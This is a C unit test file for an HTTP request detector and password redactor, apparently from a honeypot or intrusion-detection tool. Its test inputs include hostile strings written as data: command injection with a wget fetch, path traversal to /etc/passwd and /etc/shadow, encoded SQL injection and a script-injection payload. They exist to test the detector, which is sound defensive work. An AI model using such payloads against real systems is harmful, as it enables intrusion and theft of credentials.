/* Unit tests for the HTTP reporting gate and password redaction. */
#include <stdio.h>
#include <string.h>

#include "http_detect.h"

static int failures;
static char scratch[520];

#define CHECK(cond) do { if (!(cond)) { failures++; \
    printf("FAIL line %d: %s\n", __LINE__, #cond); } } while (0)

static int sus(const char *path, const char *payload)
{
    return hg_http_is_suspicious(path, payload, scratch, sizeof(scratch));
}

static const char *redact(const char *in)
{
    static char buf[256];
    strcpy(buf, in);
    hg_http_redact_passwords(buf);
    return buf;
}

int main(void)
{
    /* ordinary browsing is not reported */
    CHECK(!sus("/", ""));
    CHECK(!sus("/index.html", "query=page=2&sort=name"));
    CHECK(!sus("/administrator-guide.html", ""));
    CHECK(!sus("/logins", ""));
    CHECK(!sus(NULL, NULL));

    /* sensitive paths */
    CHECK(sus("/login", ""));
    CHECK(sus("/ADMIN", ""));
    CHECK(sus("/admin/login", ""));
    CHECK(sus("/cgi-bin/luci", ""));
    CHECK(sus("/.env", ""));
    CHECK(sus("/%61dmin", ""));                         /* encoded path */

    /* original rules still hold */
    CHECK(sus("/a/../../etc/passwd", ""));
    CHECK(sus("/x", "cmd=ls;id"));
    CHECK(sus("/x", "a=1&&wget http://h/x"));
    CHECK(sus("/x", "username=admin&password=admin"));

    /* SQL injection, plain / encoded / double-encoded */
    CHECK(sus("/item", "query=id=1' OR '1'='1"));
    CHECK(sus("/item", "query=id=1%27%20OR%20%271%27%3D%271"));
    CHECK(sus("/item", "query=id=1%2527%2520OR%25201%253D1"));
    CHECK(sus("/item", "query=id=1+UNION+SELECT+a+FROM+b"));
    CHECK(sus("/item", "query=name=x%27--"));

    /* script injection and encoded traversal */
    CHECK(sus("/search", "query=q=%3Cscript%3Ealert(1)%3C/script%3E"));
    CHECK(sus("/file", "query=p=..%2f..%2fetc%2fshadow"));

    /* no scratch buffer: raw checks still work, decoding is skipped */
    CHECK(hg_http_is_suspicious("/login", "", NULL, 0));
    CHECK(!hg_http_is_suspicious("/item", "q=1%27%20OR%201", NULL, 0));

    /* oversized and odd input does not overrun the scratch buffer */
    {
        static char big[2000];
        memset(big, '%', sizeof(big) - 1);
        CHECK(!sus("/", big));
        memset(big, 'A', sizeof(big) - 1);
        CHECK(!sus(big, big));
        CHECK(!sus("/", "%"));
        CHECK(!sus("/", "%4"));
        CHECK(!sus("/", "%00%00"));
    }

    /* redaction: ordinary passwords are starred, same length */
    CHECK(strcmp(redact("username=admin&password=hunter2"),
                 "username=admin&password=*******") == 0);
    CHECK(strcmp(redact("password=a&x=1"), "password=*&x=1") == 0);
    CHECK(strcmp(redact("query=user=bob&PWD=s3cret!"),
                 "query=user=bob&PWD=*******") == 0);
    CHECK(strcmp(redact("query=pass=abc&body=passwd=p%40ss"),
                 "query=pass=***&body=passwd=******") == 0);
    CHECK(strcmp(redact("password="), "password=") == 0);
    /* attack strings in a password field are kept for classification */
    CHECK(strcmp(redact("username=a&password=x' OR '1'='1"),
                 "username=a&password=x' OR '1'='1") == 0);
    CHECK(strcmp(redact("password=x%27%20OR%201"), "password=x%27%20OR%201") == 0);
    CHECK(strcmp(redact("password=;wget http://h/x"),
                 "password=;wget http://h/x") == 0);
    /* not a key: part of another word */
    CHECK(strcmp(redact("oldpassword_hint=abc"), "oldpassword_hint=abc") == 0);
    CHECK(strcmp(redact("compass=north"), "compass=north") == 0);
    hg_http_redact_passwords(NULL);

    printf("%s (%d failure%s)\n", failures ? "FAILED" : "http_detect: all checks passed",
           failures, failures == 1 ? "" : "s");
    return failures ? 1 : 0;
}
